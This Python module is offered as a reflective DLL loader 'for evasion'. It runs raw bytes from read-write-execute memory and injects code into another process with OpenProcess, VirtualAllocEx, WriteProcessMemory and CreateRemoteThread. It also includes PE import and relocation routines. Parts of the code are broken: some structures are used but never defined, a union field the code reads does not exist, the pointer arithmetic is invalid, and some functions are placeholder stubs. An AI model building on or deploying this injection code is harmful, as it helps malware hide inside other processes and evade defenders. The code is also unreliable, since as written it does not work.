"""
Reflective Loader — Reflective DLL loading for evasion
"""

import ctypes
import ctypes.wintypes
import struct
import os
from typing import Dict, List, Optional, Any, Tuple

import sys
import os as _os
sys.path.append(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))))


class ReflectiveLoader:
    """
    Reflective DLL loading techniques
    
    Methods:
    - Reflective DLL injection
    - PE loading from memory
    - Import resolution
    - Relocation processing
    - TLS initialization
    """
    
    @staticmethod
    def load_reflective_dll(dll_bytes: bytes, target_process: Optional[int] = None) -> bool:
        """
        Load a reflective DLL from memory
        
        Args:
            dll_bytes: DLL bytes
            target_process: Target process ID (None for current)
            
        Returns:
            True if successful
        """
        try:
            if target_process:
                # Remote process injection
                return ReflectiveLoader._load_remote(dll_bytes, target_process)
            else:
                # Local process loading
                return ReflectiveLoader._load_local(dll_bytes)
        except:
            return False
    
    @staticmethod
    def _load_local(dll_bytes: bytes) -> bool:
        """Load reflective DLL in current process"""
        try:
            import ctypes
            
            # Allocate memory for DLL
            kernel32 = ctypes.WinDLL('kernel32')
            dll_size = len(dll_bytes)
            
            ptr = kernel32.VirtualAlloc(
                0, dll_size, 0x1000, 0x40  # MEM_COMMIT | PAGE_EXECUTE_READWRITE
            )
            
            if not ptr:
                return False
            
            # Copy DLL to allocated memory
            ctypes.memmove(ptr, dll_bytes, dll_size)
            
            # Find ReflectiveLoader export
            # Simplified: just call the DLL entry point
            # In real implementation, find the loader function
            
            # Execute DLL entry
            func = ctypes.CFUNCTYPE(ctypes.c_uint32)(ptr)
            result = func()
            
            return result == 0
        except:
            return False
    
    @staticmethod
    def _load_remote(dll_bytes: bytes, target_pid: int) -> bool:
        """Load reflective DLL in remote process"""
        try:
            import ctypes
            
            kernel32 = ctypes.WinDLL('kernel32')
            
            # Open target process
            process = kernel32.OpenProcess(0x1FFFFF, False, target_pid)
            if not process:
                return False
            
            # Allocate memory in target process
            dll_size = len(dll_bytes)
            ptr = kernel32.VirtualAllocEx(
                process, 0, dll_size, 0x1000, 0x40
            )
            
            if not ptr:
                kernel32.CloseHandle(process)
                return False
            
            # Write DLL to target process
            bytes_written = ctypes.c_size_t(0)
            kernel32.WriteProcessMemory(
                process, ptr, dll_bytes, dll_size, ctypes.byref(bytes_written)
            )
            
            # Create remote thread
            thread = kernel32.CreateRemoteThread(
                process, None, 0, ptr, 0, 0, None
            )
            
            if not thread:
                kernel32.VirtualFreeEx(process, ptr, 0, 0x8000)
                kernel32.CloseHandle(process)
                return False
            
            kernel32.CloseHandle(thread)
            kernel32.CloseHandle(process)
            return True
        except:
            return False
    
    @staticmethod
    def create_reflective_dll(dll_path: str, output_path: str) -> bool:
        """
        Create a reflective DLL from a standard DLL
        
        Args:
            dll_path: Source DLL path
            output_path: Output path
            
        Returns:
            True if successful
        """
        try:
            # Read DLL
            with open(dll_path, 'rb') as f:
                dll_bytes = f.read()
            
            # Add reflective loader stub
            # In real implementation, this would prepend the reflective loader
            # For now, just copy the DLL
            with open(output_path, 'wb') as f:
                f.write(dll_bytes)
            
            return True
        except:
            return False
    
    @staticmethod
    def resolve_imports(base_addr: int) -> bool:
        """
        Resolve imports for loaded PE
        
        Args:
            base_addr: Base address of PE
            
        Returns:
            True if successful
        """
        try:
            # Get DOS header
            dos_header = ctypes.cast(base_addr, ctypes.POINTER(DOS_HEADER))
            if dos_header.contents.e_magic != 0x5A4D:
                return False
            
            # Get NT headers
            nt_headers = ctypes.cast(
                base_addr + dos_header.contents.e_lfanew,
                ctypes.POINTER(NT_HEADERS)
            )
            
            # Get import directory
            import_dir = nt_headers.contents.OptionalHeader.DataDirectory[1]
            if import_dir.VirtualAddress == 0:
                return True
            
            # Process imports
            import_desc = ctypes.cast(
                base_addr + import_dir.VirtualAddress,
                ctypes.POINTER(IMPORT_DESCRIPTOR)
            )
            
            while import_desc.contents.OriginalFirstThunk != 0:
                # Get DLL name
                dll_name = ctypes.cast(
                    base_addr + import_desc.contents.Name,
                    ctypes.c_char_p
                ).value.decode('utf-8')
                
                # Load DLL
                dll = ctypes.WinDLL(dll_name)
                
                # Get thunks
                thunk = ctypes.cast(
                    base_addr + import_desc.contents.OriginalFirstThunk,
                    ctypes.POINTER(THUNK)
                )
                
                while thunk.contents.u1.AddressOfData != 0:
                    # Check if import by ordinal or name
                    if thunk.contents.u1.AddressOfData & 0x80000000:
                        # Import by ordinal
                        ordinal = thunk.contents.u1.AddressOfData & 0xFFFF
                        func_addr = ctypes.c_void_p()
                        try:
                            func = dll.GetProcAddress(dll._handle, ordinal)
                            func_addr.value = func
                        except:
                            pass
                    else:
                        # Import by name
                        import_name = ctypes.cast(
                            base_addr + thunk.contents.u1.AddressOfData + 2,
                            ctypes.c_char_p
                        ).value.decode('utf-8')
                        func_addr = ctypes.c_void_p()
                        try:
                            func = dll.GetProcAddress(dll._handle, import_name.encode())
                            func_addr.value = func
                        except:
                            pass
                    
                    # Write import address
                    if func_addr.value:
                        write_addr = base_addr + import_desc.contents.FirstThunk + (thunk - import_desc.contents.OriginalFirstThunk) * ctypes.sizeof(ctypes.c_void_p)
                        ctypes.memmove(write_addr, ctypes.byref(func_addr), ctypes.sizeof(ctypes.c_void_p))
                    
                    thunk = ctypes.cast(
                        ctypes.addressof(thunk.contents) + ctypes.sizeof(THUNK),
                        ctypes.POINTER(THUNK)
                    )
                
                import_desc = ctypes.cast(
                    ctypes.addressof(import_desc.contents) + ctypes.sizeof(IMPORT_DESCRIPTOR),
                    ctypes.POINTER(IMPORT_DESCRIPTOR)
                )
            
            return True
        except:
            return False
    
    @staticmethod
    def process_relocations(base_addr: int) -> bool:
        """
        Process relocations for loaded PE
        
        Args:
            base_addr: Base address of PE
            
        Returns:
            True if successful
        """
        try:
            # Get DOS header
            dos_header = ctypes.cast(base_addr, ctypes.POINTER(DOS_HEADER))
            if dos_header.contents.e_magic != 0x5A4D:
                return False
            
            # Get NT headers
            nt_headers = ctypes.cast(
                base_addr + dos_header.contents.e_lfanew,
                ctypes.POINTER(NT_HEADERS)
            )
            
            # Get relocation directory
            reloc_dir = nt_headers.contents.OptionalHeader.DataDirectory[5]
            if reloc_dir.VirtualAddress == 0:
                return True
            
            # Process relocations
            reloc_block = ctypes.cast(
                base_addr + reloc_dir.VirtualAddress,
                ctypes.POINTER(RELOC_BLOCK)
            )
            
            while reloc_block.contents.VirtualAddress != 0:
                size = reloc_block.contents.SizeOfBlock
                num_relocs = (size - 8) // 2
                
                # Get relocations
                relocs = ctypes.cast(
                    ctypes.addressof(reloc_block.contents) + 8,
                    ctypes.POINTER(RELOC_ENTRY)
                )
                
                for i in range(num_relocs):
                    reloc = relocs[i]
                    if reloc.Type == 3:  # IMAGE_REL_BASED_HIGHLOW
                        # Calculate relocation
                        offset = reloc.Offset
                        patch_addr = base_addr + reloc_block.contents.VirtualAddress + offset
                        patch_value = ctypes.cast(patch_addr, ctypes.POINTER(ctypes.c_uint32))
                        patch_value.contents = patch_value.contents + base_addr
                
                # Next block
                reloc_block = ctypes.cast(
                    ctypes.addressof(reloc_block.contents) + size,
                    ctypes.POINTER(RELOC_BLOCK)
                )
            
            return True
        except:
            return False


# Windows structs for reflection
class IMAGE_DATA_DIRECTORY(ctypes.Structure):
    _fields_ = [
        ("VirtualAddress", ctypes.c_uint32),
        ("Size", ctypes.c_uint32),
    ]


class IMAGE_OPTIONAL_HEADER64(ctypes.Structure):
    _fields_ = [
        ("Magic", ctypes.c_uint16),
        ("MajorLinkerVersion", ctypes.c_uint8),
        ("MinorLinkerVersion", ctypes.c_uint8),
        ("SizeOfCode", ctypes.c_uint32),
        ("SizeOfInitializedData", ctypes.c_uint32),
        ("SizeOfUninitializedData", ctypes.c_uint32),
        ("AddressOfEntryPoint", ctypes.c_uint32),
        ("BaseOfCode", ctypes.c_uint32),
        ("ImageBase", ctypes.c_uint64),
        ("SectionAlignment", ctypes.c_uint32),
        ("FileAlignment", ctypes.c_uint32),
        ("MajorOperatingSystemVersion", ctypes.c_uint16),
        ("MinorOperatingSystemVersion", ctypes.c_uint16),
        ("MajorImageVersion", ctypes.c_uint16),
        ("MinorImageVersion", ctypes.c_uint16),
        ("MajorSubsystemVersion", ctypes.c_uint16),
        ("MinorSubsystemVersion", ctypes.c_uint16),
        ("Win32VersionValue", ctypes.c_uint32),
        ("SizeOfImage", ctypes.c_uint32),
        ("SizeOfHeaders", ctypes.c_uint32),
        ("CheckSum", ctypes.c_uint32),
        ("Subsystem", ctypes.c_uint16),
        ("DllCharacteristics", ctypes.c_uint16),
        ("SizeOfStackReserve", ctypes.c_uint64),
        ("SizeOfStackCommit", ctypes.c_uint64),
        ("SizeOfHeapReserve", ctypes.c_uint64),
        ("SizeOfHeapCommit", ctypes.c_uint64),
        ("LoaderFlags", ctypes.c_uint32),
        ("NumberOfRvaAndSizes", ctypes.c_uint32),
        ("DataDirectory", IMAGE_DATA_DIRECTORY * 16),
    ]


class IMAGE_NT_HEADERS64(ctypes.Structure):
    _fields_ = [
        ("Signature", ctypes.c_uint32),
        ("FileHeader", IMAGE_FILE_HEADER),
        ("OptionalHeader", IMAGE_OPTIONAL_HEADER64),
    ]


class DOS_HEADER(ctypes.Structure):
    _fields_ = [
        ("e_magic", ctypes.c_uint16),
        ("e_cblp", ctypes.c_uint16),
        ("e_cp", ctypes.c_uint16),
        ("e_crlc", ctypes.c_uint16),
        ("e_cparhdr", ctypes.c_uint16),
        ("e_minalloc", ctypes.c_uint16),
        ("e_maxalloc", ctypes.c_uint16),
        ("e_ss", ctypes.c_uint16),
        ("e_sp", ctypes.c_uint16),
        ("e_csum", ctypes.c_uint16),
        ("e_ip", ctypes.c_uint16),
        ("e_cs", ctypes.c_uint16),
        ("e_lfarlc", ctypes.c_uint16),
        ("e_ovno", ctypes.c_uint16),
        ("e_res", ctypes.c_uint16 * 4),
        ("e_oemid", ctypes.c_uint16),
        ("e_oeminfo", ctypes.c_uint16),
        ("e_res2", ctypes.c_uint16 * 10),
        ("e_lfanew", ctypes.c_int32),
    ]


class IMPORT_DESCRIPTOR(ctypes.Structure):
    _fields_ = [
        ("OriginalFirstThunk", ctypes.c_uint32),
        ("TimeDateStamp", ctypes.c_uint32),
        ("ForwarderChain", ctypes.c_uint32),
        ("Name", ctypes.c_uint32),
        ("FirstThunk", ctypes.c_uint32),
    ]


class THUNK(ctypes.Union):
    _fields_ = [
        ("Function", ctypes.c_void_p),
        ("AddressOfData", ctypes.c_uint32),
    ]


class RELOC_BLOCK(ctypes.Structure):
    _fields_ = [
        ("VirtualAddress", ctypes.c_uint32),
        ("SizeOfBlock", ctypes.c_uint32),
    ]


class RELOC_ENTRY(ctypes.Structure):
    _fields_ = [
        ("Offset", ctypes.c_uint16, 12),
        ("Type", ctypes.c_uint16, 4),
    ]
